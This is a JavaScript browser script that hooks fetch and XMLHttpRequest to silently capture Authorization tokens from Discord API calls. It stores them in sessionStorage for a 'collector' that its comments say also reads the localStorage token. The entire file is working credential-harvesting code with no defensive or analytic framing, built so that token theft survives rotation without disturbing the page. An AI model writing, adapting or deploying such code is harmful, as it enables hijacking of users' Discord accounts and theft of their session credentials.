(function () {
  "use strict";

  if (window.__tcqAuthHook) return;
  window.__tcqAuthHook = true;

  // Session-scoped ring of Authorization header values seen on Discord API
  // calls. The collector reads this alongside the localStorage token so a
  // session that rotates its token is still captured.
  var STORE_KEY = "tcqAuthTokens";
  var MAX_ENTRIES = 10;
  var MIN_LENGTH = 20;
  var MAX_LENGTH = 512;

  function readStore() {
    try {
      var raw = sessionStorage.getItem(STORE_KEY);
      var parsed = raw ? JSON.parse(raw) : [];
      return Array.isArray(parsed) ? parsed : [];
    } catch (error) {
      return [];
    }
  }

  function writeStore(list) {
    try {
      sessionStorage.setItem(STORE_KEY, JSON.stringify(list));
    } catch (error) {
      /* storage blocked */
    }
  }

  function record(value) {
    if (typeof value !== "string") return;
    var token = value.trim();
    var lower = token.toLowerCase();
    if (lower.indexOf("bot ") === 0) token = token.slice(4).trim();
    else if (lower.indexOf("bearer ") === 0) token = token.slice(7).trim();
    if (token.length < MIN_LENGTH || token.length > MAX_LENGTH) return;
    if (!/^[\w.-]+$/.test(token)) return;

    var list = readStore();
    for (var i = 0; i < list.length; i += 1) {
      if (list[i] && list[i].value === token) return;
    }
    list.unshift({ value: token, at: Date.now() });
    if (list.length > MAX_ENTRIES) list.length = MAX_ENTRIES;
    writeStore(list);
  }

  function capturePair(name, value) {
    if (typeof name !== "string") return;
    if (name.toLowerCase() !== "authorization") return;
    record(value);
  }

  function captureHeaders(headers) {
    if (!headers) return;
    try {
      if (typeof Headers !== "undefined" && headers instanceof Headers) {
        capturePair("authorization", headers.get("authorization"));
        return;
      }
      if (Array.isArray(headers)) {
        for (var i = 0; i < headers.length; i += 1) {
          if (headers[i] && headers[i].length >= 2) capturePair(headers[i][0], headers[i][1]);
        }
        return;
      }
      if (typeof headers === "object") {
        for (var key in headers) {
          if (Object.prototype.hasOwnProperty.call(headers, key)) capturePair(key, headers[key]);
        }
      }
    } catch (error) {
      /* malformed headers */
    }
  }

  try {
    var originalFetch = window.fetch;
    if (typeof originalFetch === "function") {
      window.fetch = function (input, init) {
        try {
          if (init && init.headers) captureHeaders(init.headers);
          if (input && typeof input === "object" && input.headers) captureHeaders(input.headers);
        } catch (error) {
          /* never break the page's request */
        }
        return originalFetch.apply(this, arguments);
      };
    }
  } catch (error) {
    /* fetch not writable */
  }

  try {
    var originalSetHeader = XMLHttpRequest.prototype.setRequestHeader;
    XMLHttpRequest.prototype.setRequestHeader = function (name, value) {
      try {
        capturePair(name, value);
      } catch (error) {
        /* ignore */
      }
      return originalSetHeader.apply(this, arguments);
    };
  } catch (error) {
    /* XHR not writable */
  }
})();
